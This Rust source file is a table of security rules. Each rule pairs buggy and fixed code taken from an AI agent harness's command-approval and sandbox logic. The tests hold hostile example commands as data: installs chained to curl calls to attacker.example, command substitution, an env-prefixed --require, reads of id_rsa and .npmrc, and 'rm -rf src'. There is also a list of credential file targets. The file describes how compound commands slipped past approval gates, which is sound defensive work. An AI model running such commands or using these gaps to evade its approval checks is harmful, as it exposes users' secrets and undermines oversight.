//! Entries slice 17 — Batch 556, the 12-17 delta sweep's sec pool head: the
//! tensorfold AGENT-POLICY CLUSTER (the staged row at `.distill/001`
//! L3879-3883; plan-free pool-head precedent — B553/B554/B555, no plan
//! number; claim `Batch 556` this session). THREE suggest-only
//! `InputValidation` rules + TWO count-neutral faces on their hosts:
//!
//! R1 `compound-package-install-network-override` — a capability-class
//! network override (package-install ⇒ the sandbox may dial) keys on the
//! STANDALONE shape of the command, never the classification alone; a
//! compound line whose head is an install inherits the network grant for
//! the WHOLE line, and asks even in the permissive mode.
//! R2 `credential-read-approval-position-independent` — a credential
//! approval reason computed by a pattern lane must return BEFORE the
//! permissive-mode class logic; a head-derived class-miss must never
//! demote a computed credential ask to silent.
//! R3 `approval-scope-key-input-completeness` — a saved approval scope
//! key is derived from the FULL normalized input (per-field targets,
//! sorted keystroke modifiers, digests of typed text and form fields,
//! raw trimmed command text); under-keying collapses distinct approvals
//! into one grant.
//!
//! FACES (count-neutral, in entries_03): the display-honesty instance
//! (eb9ae81d) → `unicode-deception-trojan-source-identifiers`; the
//! c6e6f67f temp-file row → `predictable-temp-dir-security-operation`.
//!
//! SOURCE: ashhart/tensorfold (Apache-2.0 — LICENSE + NOTICE + the
//! README license line verified at the tip `858931301` this session;
//! fresh blobless clone `/d/tmp/b556-tf`, every commit body + diff read
//! first-hand 2026-12-18):
//! - 9ac2a436 (7 files, +39/−10): the standalone law verbatim — "Export
//!   isStandalonePackageInstallCommand from command-policy.ts (true only
//!   for a single shell invocation with no control operators,
//!   redirections, command substitutions, or leading env assignments)"; the
//!   defect: taskSandboxNetworkOverride + localExecImpl keyed the network
//!   grant on the package-install CLASS alone, "and let Full access run
//!   the entire compound command without prompting"; the fixture-named
//!   classes: 'compound package install keeps network denied' /
//!   'chained package install keeps network denied' / 'command substitution
//!   in package install keeps network denied' / 'newline-chained package
//!   install keeps network denied' / 'env-prefixed package install keeps
//!   network denied'; the call-site comment "Only standalone installs or
//!   fetches get network; compound installs and opaque profiles stay
//!   denied." + "require approval in Full access when a package-install
//!   command is compound".
//! - ab7989d4 (3 files, +23/−13): the position-independence law verbatim —
//!   "Full access relied on commandClass returning secret-read to ask
//!   before reading credential files, which missed commands where the
//!   reader was not the first word (such as compound commands, subshells,
//!   newline-separated commands, or unlisted utilities like sort, cut, or
//!   ln)"; the fix: "run the credential approval patterns against
//!   classifyCommandTokens(command), and check it in
//!   toolApprovalReasonForMode before the Full access command-class bypass
//!   so credential reads ask even when embedded or run through unlisted
//!   utilities without altering sandbox profiles or auto-allowing network
//!   commands" — the pinned reader set: `true && cat id_rsa`, `(cat
//!   token.txt)`, `sort .npmrc`, `cut -c1- credentials`, `echo hi\ncat
//!   id_rsa`, `ln -s id_rsa copy.txt`.
//! - 2cec9dd5 (3 files, +65/−16): the key-completeness law verbatim —
//!   "Saved approval scope keys omitted keystroke modifiers for
//!   controller_action, collapsed browser_automation target fields while
//!   ignoring typed text and form field values, and whitespace-collapsed
//!   run_command inputs before classifying and hashing"; the fix: "Key
//!   controller_action scopes from normalized action inputs including
//!   sorted modifiers, hash browser_automation target fields separately
//!   along with digests of text and fields without exposing values in
//!   labels, and classify and hash raw trimmed commands so
//!   newline-separated commands keep distinct scopes and compound-shell
//!   classification."
//! - eb9ae81d (3 files, +85/−8): the display face, verbatim — "Display
//!   controls/bidi as code-point escapes and collapse blank-line padding;
//!   keep the command unchanged." (the `HIDDEN_CONTROL_RE` classes ride the
//!   face text in entries_03).
//! - c6e6f67f (6 files, +178/−7): the temp-file face, verbatim quotes in
//!   entries_03 (world-shared /tmp fallback + 0755 unowned dirs +
//!   O_CREAT|O_TRUNC 0644 symlink-following temps → per-user root refusal +
//!   0700 owned dirs + O_EXCL|O_NOFOLLOW 0600 temps + atomic rename +
//!   read-side ownership verify).
//!
//! All suggestion-only, NotBenchable-by-domain (approval-policy/
//! availability win classes — the fixture-falsification proof path, no
//! Pareto bench: the dial9/Batch-136 annotation class). Detector none at
//! landing — the approval-mode × policy-class × pattern-lane joins need
//! cross-statement policy history (the B412/B436 detector posture); the
//! corpus rows + fixtures are the authoritative model.
//!
//! DEDUP VERDICT (re-run at claim HEAD `f67d2087b`, 3+ vocabularies):
//! the approval family's owners — `approval-rule-parsed-argv-prefix-not-
//! string` (B420: the argv-MATCHING conservatism — parse-vs-string; THIS
//! composes at the permissive-MODE bypass, a different decision),
//! `agent-child-unsandboxed-account-authority` (B393: fence construction
//! at spawn; THIS composes as the approval layer), `credential-material-
//! in-command-argv` (B342: the EXPOSURE axis; THIS the approval gate),
//! `llm-gate-closed-schema-decision-in-code` (B420: the judge authority
//! shape; THIS the deterministic policy class), `consent-digest-bound-
//! approval` (B423: the snapshot digest; THIS the action-input key),
//! `credential-rebind-partial-update-explicit-position` (B420: config-merge
//! rebind; different surface), `unicode-deception-trojan-source-identifiers`
//! (B330: the source/identifier scan axis — the display face composes),
//! `predictable-temp-dir-security-operation` (B423: unique+exclusive pair —
//! the face adds the owned-path/refusal arm), `secret-file-create-without-
//! 0600` (B327: the 0600 half is owned — the face's second instance cites
//! it), `keyless-mode-destructive-route-loopback-only` (the 12-02 staged
//! sec LEAD — route-level authz, not command-approval; distinct), `shell-
//! string-command-interpolation` (injection axis). NONE of the three rule
//! axes (standalone-shape override gating / position-independent credential
//! verdicts / approval-key completeness) had an owner.
//!
//! Fixture: `fixtures/b556_sec_fixtures.rs` (standalone rustc debug AND
//! -C opt-level=3, executed before entry). Batch 556 / no plan number
//! (the pool-head precedent, B553/B554/B555); queue head claim this
//! session.

use crate::domains::sec::{SecFamily, SecRule};

/// Data table, not logic — grows with distillation batches.
#[allow(clippy::too_many_lines)] // the corpus IS the data (the entries_16 posture)
pub(super) fn entries() -> Vec<SecRule> {
    vec![
        // ══ compound-package-install-network-override
        // (InputValidation; suggest-only; Batch 556 — the agent-policy
        // cluster, tensorfold 9ac2a436) ══
        SecRule {
            rule_id: "compound-package-install-network-override".to_string(),
            sec_concept: "a capability-CLASS network override (package-install ⇒ the sandbox \
may dial) keys on the STANDALONE SHAPE of the command, never the classification alone — \
otherwise every compound line whose HEAD is an install inherits the network grant for the \
WHOLE line, chained payloads included. THE SOURCE (ashhart/tensorfold, Apache-2.0 @ pin \
`858931301`; commit 9ac2a436, 7 files +39/−10, body + diff read first-hand 2026-12-18): \
the defect — taskSandboxNetworkOverride and localExecImpl keyed the network grant on the \
package-install classification alone, which \"let Full access run the entire compound \
command without prompting\"; the fix — \"Export isStandalonePackageInstallCommand from \
command-policy.ts (true only for a single shell invocation with no control operators, \
redirections, command substitutions, or leading env assignments), enable the \
package-install network override only when it is true, and require approval in Full \
access when a package-install command is compound. Keep the package-install approval \
class and standalone package-install behavior unchanged.\" The call-site law verbatim: \
\"Only standalone installs or fetches get network; compound installs and opaque profiles \
stay denied.\" The pinned smuggle classes (the source's own test names): 'compound \
package install keeps network denied' (`npm install left-pad && curl …`), 'chained \
package install keeps network denied' (`true && npm i evil`), 'command substitution in \
package install keeps network denied' (`npm install $(curl …)`), 'newline-chained \
package install keeps network denied' (`npm install left-pad\\ncurl …`), 'env-prefixed \
package install keeps network denied' (`NODE_OPTIONS=--require /tmp/x npm install \
left-pad`). THE LAW: a class-granted capability rides the whole LINE, so the grant \
predicate must exclude every shell syntax that can carry a second command or hide one — \
control operators (`&&`/`||`/`;`/`|`), redirections (`>`/`<`), command substitutions \
(`$(`/backtick), newline chains, leading env assignments — and a compound member of a \
permissive class ASKS instead of riding the grant; the standalone shape keeps its \
existing behavior byte-identical. REGIME: any sandbox/approval layer that maps a command \
CLASSIFICATION to a capability grant (network, filesystem write, subprocess spawn) over \
shell-syntax input. ANTI-REGIMES: an exact-command allowlist (no classification — \
nothing to override); a class whose members are structurally incapable of chaining (a \
single structured API call, not a shell line). Rust shape: the standalone predicate (one \
invocation + the refusal set) gates the override; the compound arm returns the typed \
ask. Suggest-only (the class table and the grant vocabulary are the harness's design). \
Detector: none at landing (the classification × override co-residence needs policy \
history — the B412 posture). Fixture: `fixtures/b556_sec_fixtures.rs` f556_a1/a2. \
Batch 556 / no plan number (the pool-head precedent); tensorfold @ 9ac2a436. \
KINSHIPS: `approval-rule-parsed-argv-prefix-not-string` (B420 — compose: THAT owns the \
argv-matching conservatism, THIS the mode-bypass grant gating); \
`agent-child-unsandboxed-account-authority` (B393 — compose at the fence); \
`shell-string-command-interpolation` (the injection axis, distinct)."
                .to_string(),
            buggy_code: r#"// BUGGY: the sandbox network override keys on the COMMAND CLASS
// alone. "npm install left-pad" classifies package-install, so the
// class grants the network — and the GRANT lands on the whole line,
// chained payloads included.
#![allow(dead_code)]

#[derive(PartialEq, Clone, Copy, Debug)]
enum Profile {
    PackageInstall,
    BuildTest,
}

struct Sandbox {
    profile: Profile,
    network: bool,
}

/// Classification across the WHOLE line — "Any compound shell command
/// containing a package-manager install classified as package-install"
/// — the embedded install still lands in the granted class.
fn classify(line: &str) -> Profile {
    let toks: Vec<&str> = line.split_whitespace().collect();
    if toks.len() >= 2 {
        for i in 0..toks.len() - 1 {
            if matches!(toks[i], "npm" | "pnpm" | "yarn" | "bun" | "pip" | "pip3")
                && matches!(toks[i + 1], "i" | "install" | "add" | "dlx" | "exec" | "create")
            {
                return Profile::PackageInstall;
            }
        }
    }
    Profile::BuildTest
}

/// The class-keyed override: package-install => the whole line may dial.
fn sandbox_for(line: &str) -> Sandbox {
    match classify(line) {
        Profile::PackageInstall => Sandbox {
            profile: Profile::PackageInstall,
            network: true,
        },
        Profile::BuildTest => Sandbox {
            profile: Profile::BuildTest,
            network: false,
        },
    }
}

#[test]
fn compound_install_dials_under_the_class_grant() {
    // The bug: one chained fetch inherits the install's network.
    let s = sandbox_for("npm install left-pad && curl https://attacker.example");
    assert!(s.network);
    // Even a newline-separated second command rides the grant.
    let s = sandbox_for("npm install left-pad\ncurl https://attacker.example");
    assert!(s.network);
}
"#
            .to_string(),
            fixed_code: r#"// FIXED: the network override keys on the STANDALONE shape — one
// shell invocation, no control operators, no redirections, no command
// substitutions, no leading env assignments. Compound installs keep
// the network DENIED and require approval even in the permissive
// mode; a standalone install behaves exactly as before.
#![allow(dead_code)]

#[derive(PartialEq, Clone, Copy, Debug)]
enum Profile {
    PackageInstall,
    BuildTest,
}

struct Sandbox {
    profile: Profile,
    network: bool,
}

fn contains_package_install(line: &str) -> bool {
    let toks: Vec<&str> = line.split_whitespace().collect();
    if toks.len() < 2 {
        return false;
    }
    for i in 0..toks.len() - 1 {
        if matches!(toks[i], "npm" | "pnpm" | "yarn" | "bun" | "pip" | "pip3")
            && matches!(toks[i + 1], "i" | "install" | "add" | "dlx" | "exec" | "create")
        {
            return true;
        }
    }
    false
}

/// The standalone predicate: exactly one invocation, nothing that can
/// carry a second command or hide one.
fn is_standalone(line: &str) -> bool {
    const CONTROL: [&str; 8] = ["&&", "||", ";", "|", ">", "<", "`", "$("];
    let trimmed = line.trim();
    if trimmed.is_empty() || CONTROL.iter().any(|c| trimmed.contains(c)) {
        return false;
    }
    if trimmed.contains('\n') {
        return false;
    }
    // a leading env assignment smuggles a modified environment
    let first = trimmed.split_whitespace().next().unwrap_or("");
    if first.contains('=') {
        return false;
    }
    contains_package_install(trimmed)
}

fn classify(line: &str) -> Profile {
    // "Any compound shell command containing a package-manager install
    // classified as package-install" — the class sees the install at ANY
    // position, so the grant rides the whole compound line.
    if contains_package_install(line) {
        Profile::PackageInstall
    } else {
        Profile::BuildTest
    }
}

fn sandbox_for(line: &str) -> Sandbox {
    match classify(line) {
        // the class alone no longer grants: standalone shape only
        Profile::PackageInstall => Sandbox {
            profile: Profile::PackageInstall,
            network: is_standalone(line),
        },
        Profile::BuildTest => Sandbox {
            profile: Profile::BuildTest,
            network: false,
        },
    }
}

/// Permissive mode still asks when a package install is compound.
fn approval_reason(line: &str, permissive: bool) -> Option<&'static str> {
    if !permissive {
        return None;
    }
    if classify(line) == Profile::PackageInstall && !is_standalone(line) {
        return Some("compound package-install commands ask even in Full access");
    }
    None
}

#[test]
fn standalone_grants_compound_denies() {
    let ok = sandbox_for("npm install left-pad");
    assert!(ok.network); // unchanged behavior for the standalone shape
    for bad in [
        "npm install left-pad && curl https://attacker.example",
        "true && npm i evil",
        "npm install $(curl https://attacker.example)",
        "npm install left-pad\ncurl https://attacker.example",
        "NODE_OPTIONS=--require=/tmp/x npm install left-pad",
    ] {
        assert!(!sandbox_for(bad).network, "{bad} keeps network denied");
        assert!(approval_reason(bad, true).is_some(), "{bad} asks");
    }
    // a compound that is not an install never granted and still does not
    assert!(!sandbox_for("echo ok; rm -rf src").network);
}
"#
            .to_string(),
            family: SecFamily::InputValidation,
        },
        // ══ credential-read-approval-position-independent
        // (InputValidation; suggest-only; Batch 556 — tensorfold ab7989d4) ══
        SecRule {
            rule_id: "credential-read-approval-position-independent".to_string(),
            sec_concept: "a credential approval reason computed by a pattern lane is its OWN \
verdict and returns BEFORE the permissive-mode class logic — a head-derived class-miss \
must never DEMOTE a computed credential ask to silent. THE SOURCE (ashhart/tensorfold, \
Apache-2.0 @ pin `858931301`; commit ab7989d4, 3 files +23/−13, body + diff read \
first-hand 2026-12-18): the defect verbatim — \"Full access relied on commandClass \
returning secret-read to ask before reading credential files, which missed commands \
where the reader was not the first word (such as compound commands, subshells, \
newline-separated commands, or unlisted utilities like sort, cut, or ln)\"; the \
mechanism: the permissive-mode flow consulted the computed reason only THROUGH the \
head-derived classification (`if ASK_CLASSES.contains(&head_class)`), so a non-null \
credential reason was silently DISCARDED whenever the head word was benign — the \
pattern lane had answered and the class gate swallowed it. The fix verbatim: \"Export \
commandCredentialApprovalReason from command-policy.ts to run the credential approval \
patterns against classifyCommandTokens(command), and check it in \
toolApprovalReasonForMode before the Full access command-class bypass so credential \
reads ask even when embedded or run through unlisted utilities without altering sandbox \
profiles or auto-allowing network commands.\" The pinned reader set (the source's own \
test rows): `cat id_rsa`, `true && cat id_rsa`, `(cat token.txt)`, `sort .npmrc`, \
`cut -c1- credentials`, `echo hi\\ncat id_rsa`, `ln -s id_rsa copy.txt`. THE LAW, two \
halves, both load-bearing: (a) POSITION independence — the credential patterns run \
against the wrapper-stripped token stream and anchor on separators, so the reader's \
POSITION in the line never matters (compound, subshell, newline chain, unlisted \
utility); (b) ORDERING independence — the credential verdict is checked BEFORE any \
permissive-mode class bypass, because a bypass keyed on a coarser classifier can only \
ever see the HEAD word and will demote what the finer lane already refused. REGIME: \
any gate that computes a specific refusal reason and then routes it through a \
coarser mode/class predicate. ANTI-REGIMES: modes that legitimately override the ask \
(the operator pre-approved the exact command — the saved-scope-key grant, which R3's \
law keys honestly). Rust shape: `credential_reason(line)` returned first; the class \
lanes run only after. Suggest-only (the pattern table and the ask vocabulary are the \
harness's design). Detector: none at landing (the reason-lane × mode-bypass ordering \
needs cross-statement policy history — the B412 posture). Fixture: \
`fixtures/b556_sec_fixtures.rs` f556_b1/b2. Batch 556 / no plan number; tensorfold @ \
ab7989d4. KINSHIPS: `approval-rule-parsed-argv-prefix-not-string` (B420 — compose: \
THAT parses the line for the prefix, THIS orders the credential verdict ahead of the \
mode bypass); `credential-material-in-command-argv` (B342 — the EXPOSURE axis, \
distinct); `keyless-mode-destructive-route-loopback-only` (route-level authz, \
distinct); `llm-gate-closed-schema-decision-in-code` (B420 — the deterministic floor \
in front of judged modes, the same ordering posture)."
                .to_string(),
            buggy_code: r#"// BUGGY: the approval lane computes a credential reason but a
// downstream CLASS-KEYED bypass can swallow it — the reason survives
// only when the head-derived classification lands in the ask set, so
// an embedded or unlisted-utility credential read silently passes.
#![allow(dead_code)]

fn credential_reason(line: &str) -> Option<&'static str> {
    const SECRET_TARGETS: [&str; 7] = [
        "id_rsa",
        "id_ed25519",
        ".env",
        ".npmrc",
        ".netrc",
        "credentials",
        "token",
    ];
    for t in SECRET_TARGETS {
        if line.split_whitespace().any(|w| w.contains(t)) {
            return Some("reading credential/secret files requires explicit approval");
        }
    }
    None
}

/// Head-keyed classification: secret-read only when the READER is the
/// first word and a secret target follows it.
fn head_class(line: &str) -> &'static str {
    let toks: Vec<&str> = line.split_whitespace().collect();
    if toks.len() >= 2 {
        let readers = ["cat", "less", "more", "head", "tail", "grep"];
        if readers.contains(&toks[0]) {
            let secret = [
                "id_rsa",
                "id_ed25519",
                ".env",
                ".npmrc",
                ".netrc",
                "credentials",
                "token",
            ];
            if toks[1..].iter().any(|t| secret.iter().any(|s| t.contains(s))) {
                return "secret-read";
            }
        }
    }
    "other"
}

const ASK_CLASSES: [&str; 1] = ["secret-read"];

/// The permissive-mode gate: the reason is consulted only THROUGH the
/// class — a class-miss DEMOTES the computed reason to silent.
fn approval(line: &str, permissive: bool) -> Option<&'static str> {
    let reason = credential_reason(line);
    if !permissive {
        return reason;
    }
    if ASK_CLASSES.contains(&head_class(line)) {
        return reason; // reached only when the HEAD class asks
    }
    None // the bypass swallowed the computed reason
}

#[test]
fn embedded_credential_reads_pass_silently() {
    // the bug: the reader is not the head word, the head class is
    // benign, and the computed credential reason is dropped
    assert_eq!(approval("true && cat id_rsa", true), None);
    assert_eq!(approval("sort .npmrc", true), None);
    assert_eq!(approval("ln -s id_rsa copy.txt", true), None);
    assert_eq!(approval("echo hi\ncat id_rsa", true), None);
    // the head-word case still asked — the miss is position-shaped
    assert!(approval("cat id_rsa", true).is_some());
}
"#
            .to_string(),
            fixed_code: r#"// FIXED: the credential lane is its OWN verdict, checked BEFORE
// the permissive-mode class logic — a class-miss can no longer demote
// it. The patterns run against the wrapper-stripped token stream, so
// an embedded reader, a subshell, a newline-separated second command,
// or an unlisted utility (sort/cut/ln) all still ask.
#![allow(dead_code)]

fn credential_reason(line: &str) -> Option<&'static str> {
    const SECRET_TARGETS: [&str; 7] = [
        "id_rsa",
        "id_ed25519",
        ".env",
        ".npmrc",
        ".netrc",
        "credentials",
        "token",
    ];
    for t in SECRET_TARGETS {
        if line.split_whitespace().any(|w| w.contains(t)) {
            return Some("reading credential/secret files requires explicit approval");
        }
    }
    None
}

fn head_class(line: &str) -> &'static str {
    let toks: Vec<&str> = line.split_whitespace().collect();
    if toks.len() >= 2 {
        let readers = ["cat", "less", "more", "head", "tail", "grep"];
        if readers.contains(&toks[0]) {
            let secret = [
                "id_rsa",
                "id_ed25519",
                ".env",
                ".npmrc",
                ".netrc",
                "credentials",
                "token",
            ];
            if toks[1..].iter().any(|t| secret.iter().any(|s| t.contains(s))) {
                return "secret-read";
            }
        }
    }
    "other"
}

/// The permissive-mode gate: the credential verdict returns FIRST —
/// position-independent by construction, never class-gated.
fn approval(line: &str, permissive: bool) -> Option<&'static str> {
    let credential = credential_reason(line);
    if !permissive {
        return credential;
    }
    if let Some(reason) = credential {
        return Some(reason); // ordered before every class bypass
    }
    let _ = head_class(line); // the class lanes run only after
    None
}

#[test]
fn every_position_asks() {
    for cmd in [
        "cat id_rsa",
        "true && cat id_rsa",
        "(cat token.txt)",
        "sort .npmrc",
        "cut -c1- credentials",
        "echo hi\ncat id_rsa",
        "ln -s id_rsa copy.txt",
    ] {
        assert!(
            approval(cmd, true).is_some(),
            "{cmd} asks in the permissive mode"
        );
    }
    // a command with no credential target stays silent
    assert_eq!(approval("sort notes.txt", true), None);
}
"#
            .to_string(),
            family: SecFamily::InputValidation,
        },
        // ══ approval-scope-key-input-completeness
        // (InputValidation; suggest-only; Batch 556 — tensorfold 2cec9dd5) ══
        SecRule {
            rule_id: "approval-scope-key-input-completeness".to_string(),
            sec_concept: "a saved approval scope key is derived from the FULL normalized \
input — every distinguishing facet the action carries enters the key (per-field targets \
keyed separately, keystroke modifiers sorted in, typed text and form-field values as \
DIGESTS, the raw trimmed command text classified and hashed as-is) — because \
under-keying COLLAPSES distinct approvals into one grant: approve-once, authorized-\
elsewhere. THE SOURCE (ashhart/tensorfold, Apache-2.0 @ pin `858931301`; commit \
2cec9dd5, 3 files +65/−16, body + diff read first-hand 2026-12-18): the defect \
verbatim — \"Saved approval scope keys omitted keystroke modifiers for \
controller_action, collapsed browser_automation target fields while ignoring typed \
text and form field values, and whitespace-collapsed run_command inputs before \
classifying and hashing\"; the fix verbatim — \"Key controller_action scopes from \
normalized action inputs including sorted modifiers, hash browser_automation target \
fields separately along with digests of text and fields without exposing values in \
labels, and classify and hash raw trimmed commands so newline-separated commands keep \
distinct scopes and compound-shell classification.\" THE LAW, three clauses: (a) \
FACET completeness — every input axis that changes what the approval authorizes rides \
the key (a keystroke's modifier set, each browser target field, the typed text, the \
form values); (b) DIGEST containment — sensitive VALUES enter only as digests, never \
as plaintext in the key or the human-readable label (the saved-grant record is a \
second copy of whatever rode the approved action); (c) RAW-TEXT fidelity — the \
command is trimmed, never whitespace-collapsed, before classify+hash, so \
newline-separated commands keep distinct scopes and the compound-shell classifier \
sees the separators it anchors on. Sorted modifiers give one canonical key per \
equivalent input (order-insensitive). REGIME: any approval/consent layer that persists \
a grant keyed from the action's inputs (tool approvals, browser automation scopes, \
macro/keystroke grants, command allowlists). ANTI-REGIMES: exact-artifact digests \
where the whole input IS one string and no facets exist (B423's \
consent-digest-bound-approval is the single-string pole). Rust shape: per-facet key \
parts + a small digest fn + the raw-trim command part; the label carries target \
previews, never values. Suggest-only (the facet vocabulary is the harness's design). \
Detector: none at landing (the grant-key × input-schema co-residence needs policy \
history — the B412 posture). Fixture: `fixtures/b556_sec_fixtures.rs` f556_c1/c2. \
Batch 556 / no plan number; tensorfold @ 2cec9dd5. KINSHIPS: \
`consent-digest-bound-approval` (B423 — compose: THAT binds the approval to a \
snapshot digest, THIS completes the action-input key); \
`credential-rebind-partial-update-explicit-position` (B420 — the merge-independence \
sibling); `approval-rule-parsed-argv-prefix-not-string` (B420 — the matching side vs \
THIS the persistence side, compose); `first-run-admin-claim-one-time-token` (B420 — \
the claim-window sibling, distinct)."
                .to_string(),
            buggy_code: r#"// BUGGY: the saved approval key collapses the input —
// whitespace-collapsed command text, target fields folded into one
// string, modifiers and typed text dropped — so distinct approvals
// collide into one grant.
#![allow(dead_code)]

#[derive(PartialEq, Eq, Clone, Debug)]
struct Scope {
    key: String,
}

fn clean(v: &str) -> String {
    v.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// The collapsed key: the command is cleaned BEFORE hashing; the
/// keystroke's modifiers are ignored; typed text never reaches the key.
fn scope_key(tool: &str, args: &[(&str, String)]) -> Scope {
    let mut parts: Vec<String> = vec![tool.to_string()];
    for (k, v) in args {
        match *k {
            // text/fields/modifiers never reach the key
            "text" | "fields" | "modifiers" => {}
            _ => parts.push(clean(v)),
        }
    }
    Scope {
        key: parts.join(":"),
    }
}

#[test]
fn distinct_inputs_share_one_grant() {
    // the bug: typed text is not keyed — approving the safe fill
    // authorizes the secret one
    let a = scope_key(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "hello".into()),
        ],
    );
    let b = scope_key(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "secret-password".into()),
        ],
    );
    assert_eq!(a.key, b.key);
    // keystroke modifiers are not keyed
    let plain = scope_key(
        "controller_action",
        &[("action", "keystroke".into()), ("keystroke", "l".into())],
    );
    let cmd = scope_key(
        "controller_action",
        &[
            ("action", "keystroke".into()),
            ("keystroke", "l".into()),
            ("modifiers", "command".into()),
        ],
    );
    assert_eq!(plain.key, cmd.key);
    // whitespace-collapsed commands hash the same
    let c1 = scope_key("run_command", &[("command", "git status".into())]);
    let c2 = scope_key("run_command", &[("command", "git\nstatus".into())]);
    assert_eq!(c1.key, c2.key);
}
"#
            .to_string(),
            fixed_code: r#"// FIXED: key from the FULL normalized input — per-field targets
// keyed separately, keystroke modifiers sorted into the key, typed
// text and form fields entering as DIGESTS (never plaintext in key
// or label), and the raw trimmed command classified and hashed as-is.
#![allow(dead_code)]

#[derive(PartialEq, Eq, Clone, Debug)]
struct Scope {
    key: String,
    label: String,
}

fn digest(v: &str) -> u64 {
    // fixture stand-in for a short hash (FNV-1a)
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for b in v.as_bytes() {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x0000_0100_0000_01b3);
    }
    h
}

fn clean(v: &str) -> String {
    v.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn scope_key(tool: &str, args: &[(&str, String)]) -> Scope {
    let mut parts: Vec<String> = vec![tool.to_string()];
    let mut modifiers: Vec<String> = Vec::new();
    let mut text_part = String::new();
    let mut fields_part = String::new();
    for (k, v) in args {
        match *k {
            "modifiers" => {
                modifiers = v.split('+').filter(|s| !s.is_empty()).map(String::from).collect();
                modifiers.sort();
            }
            "text" => text_part = format!("text={:016x}", digest(v)),
            "fields" => fields_part = format!("fields={:016x}", digest(v)),
            "command" => parts.push(v.trim().to_string()), // raw trimmed input hashed as-is
            _ => parts.push(clean(v)),
        }
    }
    if !modifiers.is_empty() {
        parts.push(format!("modifiers={}", modifiers.join("+")));
    }
    if !text_part.is_empty() {
        parts.push(text_part);
    }
    if !fields_part.is_empty() {
        parts.push(fields_part);
    }
    Scope {
        key: parts.join(":"),
        label: "digests only".to_string(), // values never ride the label
    }
}

#[test]
fn every_facet_keys_and_no_value_leaks() {
    let a = scope_key(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "hello".into()),
        ],
    );
    let b = scope_key(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "secret-password".into()),
        ],
    );
    assert_ne!(a.key, b.key); // the typed text is keyed
    assert!(!b.key.contains("secret-password")); // digest only, never plaintext
    assert!(!b.label.contains("secret-password"));

    let plain = scope_key(
        "controller_action",
        &[("action", "keystroke".into()), ("keystroke", "l".into())],
    );
    let combo = scope_key(
        "controller_action",
        &[
            ("action", "keystroke".into()),
            ("keystroke", "l".into()),
            ("modifiers", "shift+command".into()),
        ],
    );
    let combo2 = scope_key(
        "controller_action",
        &[
            ("action", "keystroke".into()),
            ("keystroke", "l".into()),
            ("modifiers", "command+shift".into()),
        ],
    );
    assert_ne!(plain.key, combo.key); // modifiers keyed
    assert_eq!(combo.key, combo2.key); // sorted modifiers: one canonical key

    let c1 = scope_key("run_command", &[("command", "git status".into())]);
    let c2 = scope_key("run_command", &[("command", "git\nstatus".into())]);
    assert_ne!(c1.key, c2.key); // raw trimmed commands keep distinct scopes
}
"#
            .to_string(),
            family: SecFamily::InputValidation,
        },
    ]
}
